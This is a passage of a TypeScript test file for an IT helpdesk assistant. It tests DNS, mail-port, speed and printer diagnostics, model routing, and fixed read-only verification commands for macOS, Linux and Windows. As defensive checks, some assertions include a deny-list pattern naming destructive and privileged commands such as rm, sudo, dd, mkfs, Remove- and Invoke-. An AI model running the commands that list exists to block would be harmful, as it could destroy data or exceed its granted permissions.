  assert.equal(english.runtime.language, 'en');
  sent.length = 0;
  await local.converse({ ...request, requestId: 'r-banglish-bn', uiLanguage: 'bn' });
  assert.match(sent.join('\n'), /detectedLanguage\\?":\\?"bn\\?"/);
});

// --- 3. HTTP: /api/ai/ask wiring -------------------------------------------------------------------------------------

const rootCause = (network: Partial<NetworkSummary> | null, extra: Partial<RootCauseDetails> = {}): RootCauseDetails => ({
  topCpuProcesses: [{ name: 'Office Monitor', cpuPercent: 12, memoryMb: 256 }], topMemoryProcesses: [{ name: 'Office Monitor', memoryMb: 256, memoryPercent: 3 }],
  storageSummary: { usedPercent: 95.5, freeGb: 9, approvedCacheMb: null },
  networkSummary: network ? { ...healthy, ...network } : null, degradedServices: null, printerSummary: { spoolerRunning: true, queuedJobs: 0 }, ...extra,
});
const telemetry = (details: RootCauseDetails, n = 1): AgentTelemetryReport => ({
  schemaVersion: '1.0', sequenceNumber: n, sampledAt: new Date().toISOString(), buffered: false, platform: 'macos', agentVersion: '1.0.0',
  signals: {
    cpu: { utilizationPercent: 30, loadAvg1m: 1, coreCount: 8, runawayProcess: null },
    memory: { totalBytes: 8 * 2 ** 30, availableBytes: 0.67 * 2 ** 30, usedPercent: 91.6, swapTotalBytes: 3 * 2 ** 30, swapUsedBytes: 1.5 * 2 ** 30, swapUsedPercent: 50 },
    storage: { mounts: [{ mountPoint: '/', totalBytes: 200e9, availableBytes: 9e9, usedPercent: 95.5, inodesTotal: null, inodesAvailable: null, inodeUsedPercent: null }],
      worstUsedPercent: 95.5, worstInodeUsedPercent: null, criticalMount: '/' },
    network: { gatewayReachable: true, gatewayTarget: null, gatewayLatencyMs: 4.2, dnsReachable: true, dnsResolver: null, dnsLatencyMs: 11.5,
      gatewayPacketLossPercent: 0, gatewayJitterMs: 1.1, externalLatencyMs: 38, wifiSignalPercent: 80, vpnActive: false },
  },
  rootCause: details,
});

test('Ask AIIT runs Tier 1 diagnostics outside the model, offline, with repairAuthorized false', async t => {
  const old = process.env.AIIT_PROACTIVE_MONITORING;
  process.env.AIIT_PROACTIVE_MONITORING = '1';
  t.after(() => { if (old === undefined) delete process.env.AIIT_PROACTIVE_MONITORING; else process.env.AIIT_PROACTIVE_MONITORING = old; });
  const seed = runtimeFixture();
  const employee = seed.users[0];
  // Colleagues in the same business unit own the peer devices.
  for (const id of ['user-peer-0', 'user-peer-1', 'user-gone']) seed.users.push({ ...structuredClone(employee), id, email: `${id}@example.test` });
  const bodies: string[] = [];
  const dnsWhy = "Why my network's DNS server did not answer?";
  const refusalDefinition = 'What does EREFUSED mean?';
  const timeoutDefinition = 'What does DNS TIMEOUT mean?';
  const runtime = new GeminiRuntimeOrchestrator(readAIRuntimeConfig({
    AIIT_AI_PROVIDER: 'gemini-with-fallback', GEMINI_API_KEY: 'fixture-key', AIIT_GEMINI_MODEL_VERSION: 'gemini-test-pinned', AIIT_AI_MAX_RETRIES: '0', AIIT_AI_CACHE_TTL_MS: '0',
  }), new DeterministicMockAIOrchestrator(), { fetch: async (_url, init) => {
    const body = String(init?.body);
    bodies.push(body);
    let answer = 'Reconnect to the office Wi-Fi.';
    let confirmedFacts: string[] = [];
    if (body.includes(dnsWhy)) {
      answer = 'The gateway has 20% packet loss, so DNS is not reachable.';
      confirmedFacts = ['DNS did not answer.'];
    } else if (body.includes(refusalDefinition) || body.includes(timeoutDefinition)) {
      answer = body.includes('(TIMEOUT)') ? 'Your home router is blocking the system DNS server.'
        : 'The computer refused the request because it could not reach the office gateway.';
      confirmedFacts = [answer];
    }
    return Response.json({ modelVersion: 'gemini-test-pinned', usageMetadata: { promptTokenCount: 700, candidatesTokenCount: 100 },
      candidates: [{ finishReason: 'STOP', content: { parts: [{ text: JSON.stringify({ category: null, severity: 'LOW', disposition: 'READ_ONLY_CHECKS', language: 'en',
        answer, confirmedFacts, hypotheses: [], clarifyingQuestion: null, readOnlyChecks: [], citedEvidence: [], confidence: 0.8 }) }] } }] });
  } });
  const probed: string[] = [];
  const dnsQueries: string[] = [];
  const speedRuns: string[][] = [];
  const successfulDns = resolver({ a: ['93.184.216.34'], mx: [{ exchange: 'mx1.acme-mail.com', priority: 10 }], txt: [['v=spf1 -all']], dmarc: [['v=DMARC1; p=reject']] });
  const failedResolver = (code: string) => {
    const error = Object.assign(new Error(code), { code });
    return resolver({ a: error, aaaa: error, mx: error, txt: error, dmarc: error });
  };
  const failures = new Map([
    ['google.com', failedResolver('EREFUSED')],
    ['upstra.com', failedResolver('TIMEOUT')],
  ]);
  const systemDns = (host: string) => failures.get(host.replace(/^_dmarc\./, '')) ?? successfulDns;
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'aiit-tier1-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const file = path.join(dir, 'db.json');
  fs.writeFileSync(file, JSON.stringify(seed));
  const app = createServer(() => new EnterpriseDataStore(file), undefined, undefined, undefined, undefined, {
    aiRuntime: runtime,
    tier1: {
      resolver: {
        resolve4: host => { dnsQueries.push(`system:${host}`); return systemDns(host).resolve4(host); },
        resolve6: host => systemDns(host).resolve6(host),
        resolveMx: host => systemDns(host).resolveMx(host),
        resolveTxt: host => systemDns(host).resolveTxt(host),
      },
      fallbackResolver: {
        ...successfulDns,
        resolve4: host => { dnsQueries.push(`public:${host}`); return successfulDns.resolve4(host); },
      },
      lookup: async host => { probed.push(`lookup:${host}`); return ['93.184.216.34']; },
      probe: async target => { probed.push(`probe:${target.port}`); return target.port === 587
        ? { tcpMs: null, tlsMs: null, bannerMs: null, bannerOk: false, error: 'TIMEOUT' }
        : { tcpMs: 25, tlsMs: target.tls ? 40 : null, bannerMs: 90, bannerOk: true, error: null }; },
      speed: { platform: 'darwin', available: () => true, runner: async (file, args) => { speedRuns.push([file, ...args]); return networkQualityJson; } },
    },
  });
  const login = async (email: string) => (await app.inject({ method: 'POST', url: '/api/auth/login', body: { email } })).data.token as string;
  const admin = await login('cto@example.test');
  const token = await login(employee.email);
  const enroll = async (hostname: string, details: RootCauseDetails) => {
    const issued = await app.inject({ method: 'POST', url: '/api/terminal/devices/enrollment-tokens', token: admin, body: {
      expectedHostname: hostname, platform: 'macos', assignedUserId: employee.id, sbuId: employee.sbuId } });
    const enrolled = await app.inject({ method: 'POST', url: '/api/terminal/devices/enroll', body: {
      enrollmentToken: issued.data.enrollmentToken, hostname, platform: 'macos', capabilities: { telemetryProtocolVersion: '1.0' } } });
    assert.equal(enrolled.status, 201);
    const id = enrolled.data.device.id as string;
    const send = async (report: RootCauseDetails, n: number) => {
      const envelope = signAgentTelemetryEnvelope({ deviceId: id, report: telemetry(report, n) }, Buffer.from(enrolled.data.jobVerificationKeyHex, 'hex'));
      const accepted = await app.inject({ method: 'POST', url: '/api/terminal/agent/telemetry', body: { envelopes: [envelope] },
        headers: { 'x-agent-device-id': id, 'x-agent-credential-id': enrolled.data.credentialId, 'x-agent-secret': enrolled.data.credentialSecret } });
      assert.equal(accepted.status, 200, JSON.stringify(accepted.data));
    };
    await send(details, 1);
    return { id, send };
  };
  const reassign = (id: string, userId: string) => {
    const device = app.store.getState().managedDevices!.find(item => item.id === id)!;
    device.assignedUserId = userId;
    app.store.persist();
  };
  const ask = (message: string, extra: Record<string, unknown> = {}) => app.inject({ method: 'POST', url: '/api/ai/ask', token, body: { message, ...extra } });

  const mine = await enroll('tier1-own', rootCause({ externalLatencyMs: 180, externalPacketLossPercent: 10 }));
  const isp = await ask('Why is my internet so slow?');
  assert.equal(isp.status, 200);
  assert.equal(isp.data.intent, 'TIER1_DIAGNOSTIC');
  assert.equal(isp.data.aiRuntime.provider, 'tier1-diagnostics');
  assert.equal(isp.data.diagnosticReport.verdict, 'ISP_OR_UPSTREAM');
  assert.match(isp.data.answer, /internet path beyond it is slow/);
  assert.match(isp.data.diagnosticReport.text, /Internet: 180 ms · jitter 2 ms · loss 10%/);
  assert.match(isp.data.diagnosticReport.text, /Other devices in your unit checked: 0 \(0 degraded\)/);
  assert.equal(isp.data.repairAuthorized, false);
  assert.equal(isp.data.escalate, true);
  assert.equal(bodies.length, 0, 'no model call');
  assert.equal(isp.data.verifyCommand.platform, 'macos');
  assert.match(isp.data.verifyCommand.command, /^GW=\$\(route -n get default/);

  // Two degraded devices elsewhere in the same unit turn this into an infrastructure verdict (counts only).
  for (const [index, peer] of [{ externalPacketLossPercent: 30 }, { gatewayReachable: false }].entries()) {
    const device = await enroll(`tier1-peer-${index}`, rootCause(peer));
    reassign(device.id, `user-peer-${index}`);
  }
  const shared = await ask('amar net khub slow keno');
  assert.equal(shared.data.diagnosticReport.verdict, 'INFRASTRUCTURE_MULTI_DEVICE');
  assert.match(shared.data.answer, /2 other devices in your unit/);
  assert.doesNotMatch(JSON.stringify(shared.data), /tier1-peer|user-peer/);

  // DNS fault on an otherwise healthy path recommends the consent-gated Flush DNS safe fix.
  await mine.send(rootCause({ dnsLatencyMs: 900 }), 2);
  for (const id of app.store.getState().managedDevices!.filter(item => item.assignedUserId !== employee.id).map(item => item.id)) reassign(id, 'user-gone');
  app.store.getState().managedDevices!.filter(item => item.assignedUserId === 'user-gone').forEach(item => { item.status = 'REVOKED'; });
  app.store.persist();
  const dnsFault = await ask('Websites are slow to open on wifi');
  assert.equal(dnsFault.data.diagnosticReport.verdict, 'DNS_FAULT');
  assert.deepEqual(dnsFault.data.diagnosticReport.suggestedRepair, { id: 'repair.network.flush_dns_cache', label: 'Flush DNS cache' });
  assert.equal(dnsFault.data.repairAuthorized, false);

  // Server-side DNS and mail port probes (injected transports: nothing leaves the machine).
  const dns = await ask('Please check DNS for acme-mail.com');
  assert.equal(dns.data.diagnosticReport.probe, 'diag.network.dns_troubleshoot');
  assert.match(dns.data.diagnosticReport.text, /MX \([\d.]+ ms\): 10 mx1\.acme-mail\.com/);
  assert.match(dns.data.diagnosticReport.text, /DMARC: present \(p=reject\)/);
  assert.equal(dns.data.verifyCommand.command, 'scutil --dns | grep nameserver | head -n 5; nslookup acme-mail.com; nslookup acme-mail.com 8.8.8.8; nslookup acme-mail.com 1.1.1.1; nslookup -type=MX acme-mail.com 8.8.8.8');
  assert.match(dns.data.diagnosticReport.text, /^System DNS: OK$/m);
  // A DNS follow-up that names no domain checks the one named earlier in the conversation, not the Wi-Fi.
  const followUp = await ask('investigate the system DNS failure', { history: [{ role: 'user', text: 'Please check DNS for acme-mail.com' }, { role: 'assistant', text: 'DNS for acme-mail.com looks healthy.' }] });
  assert.equal(followUp.data.intent, 'TIER1_DIAGNOSTIC');
  assert.equal(followUp.data.diagnosticReport.probe, 'diag.network.dns_troubleshoot');
  assert.equal(followUp.data.diagnosticReport.data.domain, 'acme-mail.com');
  // Domain only: the host comes from MX, which receives mail on 25 only, so only 25 is probed and verified.
  const mail = await ask('Email not sending to someone@acme-mail.com');
  assert.equal(mail.data.diagnosticReport.probe, 'diag.mail.port_bottleneck');
  assert.equal(mail.data.diagnosticReport.data.mail.host, 'mx1.acme-mail.com');
  assert.equal(mail.data.diagnosticReport.verdict, 'HEALTHY');
  assert.match(mail.data.answer, /answers quickly on port 25/);
  assert.deepEqual(probed.filter(item => item.startsWith('probe:')), ['probe:25']);
  assert.doesNotMatch(mail.data.diagnosticReport.text, /^(?:465|587|993):/m);
  assert.match(mail.data.diagnosticReport.text, /^Target: mx1\.acme-mail\.com \(93\.184\.216\.34\)\nScope: MX inbound \(port 25\)\n/);
  assert.equal(mail.data.verifyCommand.command, 'nc -vz -w 3 mx1.acme-mail.com 25');
  // An explicit mail host keeps all four ports.
  probed.length = 0;
  const explicit = await ask('Outlook stuck in outbox, smtp.acme-mail.com port 587');
  assert.equal(explicit.data.diagnosticReport.data.mail.host, 'smtp.acme-mail.com');
  assert.equal(explicit.data.diagnosticReport.verdict, 'TCP_BLOCKED');
  assert.match(explicit.data.answer, /port 587 is blocked/);
  assert.match(explicit.data.diagnosticReport.text, /^587: TCP n\/a · greeting n\/a · TCP_BLOCKED \(TIMEOUT\)$/m, 'the probe\'s reason');
  assert.match(explicit.data.diagnosticReport.text, /^Target: smtp\.acme-mail\.com \(93\.184\.216\.34\)\nScope: Mail server \(ports 25, 465, 587, 993\)\n/);
  assert.match(explicit.data.diagnosticReport.text, /^25: TCP 25 ms · greeting 90 ms · HEALTHY$/m, 'no reason on a healthy port');
  assert.equal(explicit.data.diagnosticReport.data.mail.address, '93.184.216.34');
  assert.deepEqual(probed.filter(item => item.startsWith('probe:')).sort(), ['probe:25', 'probe:465', 'probe:587', 'probe:993']);
  assert.equal(explicit.data.verifyCommand.command, 'nc -vz -w 3 smtp.acme-mail.com 25 465 587 993');
  // "Check my mail" with only an address: MX lookup for the domain, then the top MX host's mail ports.
  probed.length = 0;
  const check = await ask('My mail is first.last@acme-mail.com. Check my mail');
  assert.equal(check.data.intent, 'TIER1_DIAGNOSTIC');
  assert.equal(check.data.diagnosticReport.probe, 'diag.mail.port_bottleneck');
  assert.equal(check.data.diagnosticReport.data.mail.host, 'mx1.acme-mail.com');
  assert.deepEqual(probed.filter(item => item.startsWith('lookup:')), ['lookup:mx1.acme-mail.com']);
  assert.equal(check.data.verifyCommand.command, 'nc -vz -w 3 mx1.acme-mail.com 25');
  assert.deepEqual(probed.filter(item => item.startsWith('probe:')), ['probe:25']);
  assert.equal(check.data.repairAuthorized, false);
  assert.equal(bodies.length, 0, 'no model call for any Tier 1 answer');

  // On-demand speed test: Tier 1, not a DEVICE_STATUS reading; one run shared by repeated asks.
  const speed = await ask('Check my internet speed');
  assert.equal(speed.status, 200);
  assert.equal(speed.data.intent, 'TIER1_DIAGNOSTIC');
  assert.equal(speed.data.diagnosticReport.probe, 'diag.network.speed_test');
  assert.equal(speed.data.diagnosticReport.verdict, 'HEALTHY');
  assert.match(speed.data.answer, /Download 245\.3 Mbps, upload 38\.7 Mbps, responsiveness 1234 RPM/);
  assert.equal(speed.data.repairAuthorized, false);
  assert.equal(speed.data.escalate, false);
  assert.equal(speed.data.verifyCommand.command, 'networkQuality');
  assert.doesNotMatch(speed.data.answer, /networkQuality|CHECK_|RESTART_|\bK[1-5]\b/);
  const speedBn = await ask('আমার ইন্টারনেট স্পিড কত?');
  assert.equal(speedBn.data.diagnosticReport.probe, 'diag.network.speed_test');
  assert.match(speedBn.data.answer, /ডাউনলোড 245\.3 Mbps/);
  assert.deepEqual(speedRuns, [[NETWORK_QUALITY_PATH, '-c', '-M', '20']], 'fixed binary and arguments, run once for both asks');
  assert.equal(bodies.length, 0, 'no model call for the speed test');

  // Printer: spooler stopped.
  await mine.send(rootCause(null, { printerSummary: { spoolerRunning: false, queuedJobs: null } }), 3);
  const printer = await ask('My printer is not printing');
  assert.equal(printer.data.diagnosticReport.verdict, 'SPOOLER_STOPPED');
  assert.equal(printer.data.diagnosticReport.suggestedRepair.id, 'repair.printer.restart_spooler');
  assert.equal(printer.data.verifyCommand.command, 'lpstat -r; lpstat -p -d; lpstat -o');

  // Bug A: a network question that reaches the model never brings in the disk alert guide (disk is 95.5% full).
  const viaModel = await ask('amar net khub slow keno');
  assert.equal(viaModel.data.aiRuntime.provider, 'gemini-runtime', 'no network summary, so the model answers');
  assert.equal(bodies.length, 1);
  assert.doesNotMatch(bodies[0]!, /low disk space|proactive-low-disk-space|kb-proactive-disk/i);
  assert.ok(!viaModel.data.citations.some((item: { articleId: string }) => item.articleId === 'kb-proactive-disk'));

  // Topic switch: after a full device-details turn (disk 95.5% full), "How to reduce jitter?" is about jitter only.
  const deviceTurn = await ask('Give me full details of my device');
  assert.match(deviceTurn.data.answer, /disk|storage/i, 'turn 1 does talk about the full disk');
  const deviceHistory = [{ role: 'user', text: 'Give me full details of my device' }, { role: 'assistant', text: deviceTurn.data.answer }];
  const beforeJitter = bodies.length;
  const jitter = await ask('How to reduce jitter?', { history: deviceHistory });
  assert.equal(jitter.status, 200);
  assert.equal(jitter.data.aiRuntime.provider, 'gemini-runtime');
  assert.equal(bodies.length, beforeJitter + 1);
  const jitterData = JSON.parse(bodies.at(-1)!).contents[0].parts[0].text as string;
  assert.doesNotMatch(jitterData, /low disk space|proactive-low-disk-space|kb-proactive-disk|"deviceScans"/i, 'no disk guide or device scan in the prompt');
  assert.match(jitterData, /CHECK_NETWORK_LINK/, 'network checks are the allowed ones');
  assert.ok(!jitter.data.citations.some((item: { articleId: string }) => item.articleId === 'kb-proactive-disk'));
  assert.doesNotMatch(jitter.data.answer, /disk|storage|95/i);
  assert.equal(jitter.data.repairAuthorized, false);
  assert.notEqual(jitter.data.intent, 'DEVICE_STATUS');

  // A topicless follow-up still carries the earlier Wi-Fi turn into retrieval and the allowed checks.
  const beforeNext = bodies.length;
  const next = await ask('What should I do next?', { history: [{ role: 'user', text: 'My Wi-Fi keeps disconnecting' }, { role: 'assistant', text: 'Reconnect to the office Wi-Fi.' }] });
  assert.equal(next.status, 200);
  assert.equal(bodies.length, beforeNext + 1);
  const nextData = JSON.parse(bodies.at(-1)!).contents[0].parts[0].text as string;
  assert.match(nextData, /CHECK_NETWORK_LINK/, 'the earlier Wi-Fi turn sets the topic');
  assert.doesNotMatch(nextData, /kb-proactive-disk|low disk space/i);
  assert.equal(next.data.repairAuthorized, false);

  // Bug B: a ping reading shows only network information, not the disk or memory alerts.
  const ping = await ask('Amar device er ping koto?');
  assert.equal(ping.data.intent, 'DEVICE_STATUS');
  assert.equal(ping.data.metricFocus, 'network');
  assert.match(ping.data.answer, /Network: gateway 4\.2 ms · DNS 11\.5 ms/);
  assert.deepEqual(ping.data.verifyCommand, verifyCommandForMetric('network', 'macos'));
  assert.match(ping.data.verifyCommand.command, /ping -c 5 -i 0\.2 1\.1\.1\.1/);
  const dnsReading = await ask('What is my DNS now?');
  assert.equal(dnsReading.data.intent, 'DEVICE_STATUS');
  assert.equal(dnsReading.data.metricFocus, 'network');
  assert.equal(dnsReading.data.verifyCommand.command, 'scutil --dns | grep nameserver | head -n 4 && dig google.com | grep -E "status:|SERVER:|Query time:"');
  const cpu = await ask('What is my CPU usage now?');
  assert.equal(cpu.data.intent, 'DEVICE_STATUS');
  assert.equal(cpu.data.verifyCommand.command, 'top -l 2 -n 5 -o cpu -stats pid,command,cpu | tail -n 15');
  assert.equal(viaModel.data.verifyCommand, undefined, 'never on a model answer');
  assert.doesNotMatch(ping.data.answer, /disk|memory/i);
  const status = await ask('Check my device status');
  assert.match(status.data.answer, /disk|storage/i, 'the full status still lists every open alert');

  // Concept and "why did it fail" follow-ups reach the model with history; an explicit re-test re-runs the probe.
  const dnsHistory = [{ role: 'user', text: 'Please check DNS for acme-mail.com' }, { role: 'assistant', text: 'DNS for acme-mail.com looks healthy.' }];
  const concept = await ask('What is DNS?', { history: dnsHistory });
  assert.equal(concept.data.aiRuntime.provider, 'gemini-runtime');
  assert.notEqual(concept.data.intent, 'DEVICE_STATUS');
  const why = await ask('Why my network dns did not answer?', { history: dnsHistory });
  assert.equal(why.data.aiRuntime.provider, 'gemini-runtime');
  assert.equal(why.data.diagnosticReport, undefined);
  // The AIIT turn may carry the drawer it showed; the API accepts it and still answers through the model.
  const withReport = await ask('Why my network dns did not answer?', { history: [dnsHistory[0], { ...dnsHistory[1], report: { title: 'DNS check: acme-mail.com', text: 'System DNS (103.248.12.62): FAILED (EREFUSED)\nPublic DNS (1.1.1.1, 8.8.8.8): OK' } }] });
  assert.equal(withReport.status, 200);
  assert.equal(withReport.data.aiRuntime.provider, 'gemini-runtime');
  const again = await ask('Check again', { history: dnsHistory });
  assert.equal(again.data.intent, 'TIER1_DIAGNOSTIC');
  assert.equal(again.data.diagnosticReport.probe, 'diag.network.dns_troubleshoot');
  assert.equal(again.data.diagnosticReport.data.domain, 'acme-mail.com');

  // A signed gateway ping sample is separate from the resolver outcomes in the earlier DNS probe.
  await mine.send(rootCause({ gatewayLatencyMs: 16.5, dnsLatencyMs: 9.93, packetLossPercent: 20 }), 4);
  const dnsQuestion = 'Investigate the system DNS failure for google.com';
  const refusedWithFallback = await ask(dnsQuestion);
  const { title, text } = refusedWithFallback.data.diagnosticReport;
  assert.deepEqual(dnsQueries.slice(-2), ['system:google.com', 'public:google.com']);
  assert.equal(refusedWithFallback.data.diagnosticReport.data.resolvedVia, 'public-fallback');
  assert.match(text, /System DNS: FAILED \(EREFUSED\)\nPublic DNS .*: OK/);
  const probesBeforeExplanation = dnsQueries.length;
  const modelCallsBeforeExplanation = bodies.length;
  const explanation = await ask(dnsWhy, { history: [
    { role: 'user', text: dnsQuestion },
    { role: 'assistant', text: refusedWithFallback.data.answer, report: { title, text } },
  ] });
  assert.equal(explanation.status, 200);
  assert.equal(explanation.data.aiRuntime.provider, 'gemini-runtime');
  assert.equal(explanation.data.aiRuntime.fallback, false);
  assert.equal(bodies.length, modelCallsBeforeExplanation + 1);
  assert.equal(dnsQueries.length, probesBeforeExplanation);
  assert.equal(explanation.data.diagnosticReport, undefined);
  assert.equal(explanation.data.verifyCommand, undefined);
  assert.equal(explanation.data.repairAuthorized, false);
  const modelInput = JSON.parse(bodies.at(-1)!).contents[0].parts[0].text;
  const prompt = JSON.parse(modelInput.slice(modelInput.indexOf('{')));
  assert.equal(prompt.latestEmployeeMessage, dnsWhy);
  assert.deepEqual(prompt.earlierDiagnostics, [{ title, lines: text.split('\n') }]);
  assert.equal(prompt.deviceScans, undefined);
  assert.deepEqual(prompt.diagnostics, []);
  assert.match(explanation.data.answer, /resolver refused the query \(EREFUSED\).*public DNS succeeded/);
  assert.match(explanation.data.confirmedFacts.join(' '), /refused.*public DNS succeeded/);
  assert.doesNotMatch(JSON.stringify(explanation.data), /20% packet loss|DNS is not reachable|DNS did not answer/i);

  await t.test('standalone EREFUSED defines a DNS refusal without probing or citing the gateway guide', async () => {
    const probeCount = dnsQueries.length;
    const modelCount = bodies.length;
    const result = await ask(refusalDefinition);
    assert.equal(result.status, 200);
    assert.equal(result.data.aiRuntime.provider, 'gemini-runtime');
    assert.equal(result.data.aiRuntime.fallback, false);
    assert.equal(bodies.length, modelCount + 1);
    assert.equal(dnsQueries.length, probeCount);
    assert.equal(result.data.diagnosticReport, undefined);
    assert.equal(result.data.verifyCommand, undefined);
    assert.equal(result.data.repairAuthorized, false);
    const promptBody = JSON.parse(bodies.at(-1)!).contents[0].parts[0].text;
    const definitionPrompt = JSON.parse(promptBody.slice(promptBody.indexOf('{')));
    assert.equal(definitionPrompt.latestEmployeeMessage, refusalDefinition);
    assert.deepEqual(definitionPrompt.knowledge, []);
    assert.deepEqual(definitionPrompt.diagnostics, []);
    assert.equal(definitionPrompt.deviceScans, undefined);
    assert.match(result.data.answer, /EREFUSED means the DNS resolver replied and refused to perform the lookup/);
    assert.match(result.data.confirmedFacts.join(' '), /DNS resolver replied and refused/);
    assert.doesNotMatch(JSON.stringify(result.data), /office gateway|computer refused/i);
  });

  await t.test('an EREFUSED explanation after a TIMEOUT preserves the earlier successful fallback without probing', async () => {
    const dnsQuestion = 'Check DNS for upstra.com';
    const first = await ask(dnsQuestion);
    assert.equal(first.status, 200);
    const { title, text, data } = first.data.diagnosticReport;
    assert.equal(data.systemError, 'TIMEOUT');
    assert.equal(data.resolvedVia, 'public-fallback');
    assert.match(text, /Public DNS .*: OK/);
    assert.deepEqual(dnsQueries.slice(-2), ['system:upstra.com', 'public:upstra.com']);

    const history = [
      { role: 'user', text: dnsQuestion },
      { role: 'assistant', text: first.data.answer, report: { title, text } },
    ];
    const probeCount = dnsQueries.length;
    const modelCount = bodies.length;
    const refusedMeaning = await ask(refusalDefinition, { history });
    assert.match(refusedMeaning.data.answer, /EREFUSED means the DNS resolver replied/);
    const timeoutMeaning = await ask(timeoutDefinition, { history });
    for (const result of [refusedMeaning, timeoutMeaning]) {
      assert.equal(result.status, 200);
      assert.equal(result.data.aiRuntime.provider, 'gemini-runtime');
      assert.equal(result.data.aiRuntime.fallback, false);
      assert.equal(result.data.diagnosticReport, undefined);
      assert.equal(result.data.verifyCommand, undefined);
      assert.equal(result.data.repairAuthorized, false);
      assert.match(result.data.answer, /no response from the system resolver before the deadline \(TIMEOUT\).*public DNS succeeded/);
      assert.match(result.data.confirmedFacts.join(' '), /\(TIMEOUT\).*public DNS succeeded/);
      assert.doesNotMatch(JSON.stringify(result.data), /home router|blocking the system DNS/i);
    }
    assert.equal(bodies.length, modelCount + 2);
    assert.equal(dnsQueries.length, probeCount);
  });
});

// --- 4. Verify in Terminal commands -----------------------------------------------------------------------------------

test('verifyCommandForMetric returns the fixed read-only command for every metric and platform', () => {
  const winCpu = 'Get-CimInstance Win32_Processor | Format-Table Name,LoadPercentage -AutoSize';
  const winRam = "Get-CimInstance Win32_OperatingSystem | Format-Table @{N='RAM Used GB';E={[math]::Round(($_.TotalVisibleMemorySize-$_.FreePhysicalMemory)/1MB,1)}}," +
    "@{N='RAM Total GB';E={[math]::Round($_.TotalVisibleMemorySize/1MB,1)}},@{N='% Used';E={[math]::Round(100*($_.TotalVisibleMemorySize-$_.FreePhysicalMemory)/$_.TotalVisibleMemorySize,1)}} -AutoSize";
  const winDisk = (total: string) => "Get-CimInstance Win32_LogicalDisk -Filter \"DriveType=3\" | Format-Table @{N='Drive';E={$_.DeviceID}}," +
    "@{N='Used GB';E={[math]::Round(($_.Size-$_.FreeSpace)/1GB,1)}},@{N='Free GB';E={[math]::Round($_.FreeSpace/1GB,1)}}," +
    `${total}@{N='% Used';E={if($_.Size){[math]::Round(100*($_.Size-$_.FreeSpace)/$_.Size,1)}}} -AutoSize`;
  const expected: Record<string, Record<string, string>> = {
    cpu: { macos: 'top -l 2 -n 5 -o cpu -stats pid,command,cpu | tail -n 15', linux: 'top -bn1 -o %CPU | head -n 15',
      windows: `${winCpu}; Get-Process | Sort-Object CPU -Descending | Select-Object -First 5 Name,Id,@{N='CPU_s';E={[math]::Round($_.CPU,1)}} | Format-Table -AutoSize` },
    memory: { macos: 'vm_stat && sysctl vm.swapusage && top -l 1 -n 5 -o mem -stats pid,command,mem | tail -n 10',
      linux: 'free -h && ps -eo pid,comm,%mem --sort=-%mem | head -n 6',
      windows: `${winRam}; Get-Process | Sort-Object WorkingSet64 -Descending | Select-Object -First 5 Name,Id,@{N='RAM_MB';E={[math]::Round($_.WorkingSet64/1MB,0)}} | Format-Table -AutoSize` },
    disk: { macos: 'df -H /System/Volumes/Data', linux: 'df -h /', windows: winDisk("@{N='Total GB';E={[math]::Round($_.Size/1GB,1)}},") },
    network: {
      macos: 'GW=$(route -n get default | awk \'/gateway:/{print $2}\'); ping -c 5 -i 0.2 "$GW"; ping -c 5 -i 0.2 1.1.1.1; dig google.com | grep -E "status:|SERVER:|Query time:"',
      linux: 'GW=$(ip route show default | awk \'{print $3; exit}\'); ping -c 5 -i 0.2 "$GW"; ping -c 5 -i 0.2 1.1.1.1; dig google.com | grep -E "status:|SERVER:|Query time:"',
      windows: "$gw = (Get-NetRoute -DestinationPrefix '0.0.0.0/0' | Sort-Object RouteMetric | Select-Object -First 1).NextHop; " +
        "if ($gw) { Test-Connection $gw -Count 3 } else { 'No default gateway found' }; Test-Connection 1.1.1.1 -Count 5; " +
        '"DNS lookup: $([math]::Round((Measure-Command { Resolve-DnsName google.com }).TotalMilliseconds,1)) ms"' },
    all: { macos: 'top -l 1 -n 3 -o cpu -stats pid,command,cpu,mem | head -n 15 && vm_stat | head -n 6 && df -H /System/Volumes/Data',
      linux: 'uptime && free -h && df -h /', windows: `${winCpu}; ${winRam}; ${winDisk('')}` },
  };
  for (const [focus, byOs] of Object.entries(expected)) {
    for (const [os, command] of Object.entries(byOs)) {
      const result = verifyCommandForMetric(focus as 'cpu', os as 'macos');
      assert.equal(result.command, command, `${focus}/${os}`);
      assert.equal(result.platform, os);
      assert.ok(result.label.length > 0);
      assert.doesNotMatch(result.command, /\b(?:rm|sudo|kill|chmod|chown|mv|dd|mkfs|shutdown|reboot|Stop-|Remove-|Set-|Restart-)\b/);
    }
  }
  assert.equal(verifyCommandForMetric('disk').platform, 'macos', 'macOS is the default');
});

test('Windows verify commands are read-only one-liners that parse the same on PowerShell 5.1 and 7', () => {
  const commands = [...(['cpu', 'memory', 'disk', 'network', 'all'] as const).map(focus => verifyCommandForMetric(focus, 'windows')),
    verifyCommandForMetric('network', 'windows', 'check dns'),
    ...['diag.network.speed_test', 'diag.network.slow_internet', 'diag.printer.spooler', 'diag.audio.service'].map(probe => verifyCommandForTier1(probe, 'windows')!),
    verifyCommandForTier1('diag.network.dns_troubleshoot', 'windows', 'acme-mail.com')!, verifyCommandForTier1('diag.mail.port_bottleneck', 'windows', 'smtp.acme-mail.com')!];
  const allowedVerbs = new Set(['Get', 'Select', 'Sort', 'Format', 'Measure', 'Test', 'Resolve', 'ForEach', 'Where', 'New', 'Out']);
  for (const { command } of commands) {
    for (const [, verb] of command.matchAll(/\b([A-Z][A-Za-z]+)-[A-Z][A-Za-z]+\b/g)) assert.ok(allowedVerbs.has(verb!), `${verb} in ${command}`);
    // PowerShell 7-only syntax, cmdlets removed from 7, and line breaks that would split the paste.
    assert.doesNotMatch(command, /&&|\|\||\?\?|Get-WmiObject|-TargetName|\n|Invoke-|New-(?!Object Net\.WebClient)/);
    for (const [open, close] of ['()', '{}', '[]']) assert.equal(command.split(open!).length, command.split(close!).length, `${open}${close} in ${command}`);
    assert.equal(command.split("'").length % 2, 1, 'single quotes are paired');
    assert.equal(command.split('"').length % 2, 1, 'double quotes are paired');
  }
  // Mixed objects on one line print as blank rows unless every part is formatted.
  for (const focus of ['cpu', 'memory', 'disk', 'all'] as const) {
    for (const part of verifyCommandForMetric(focus, 'windows').command.split('; ')) assert.match(part, /\| Format-Table .*-AutoSize$/);
  }
  assert.equal(verifyCommandForMetric('memory', 'windows').label, 'Check memory usage and the heaviest processes');
});

test('verifyCommandForTier1 validates targets and never lets a hostname break out of the command', () => {
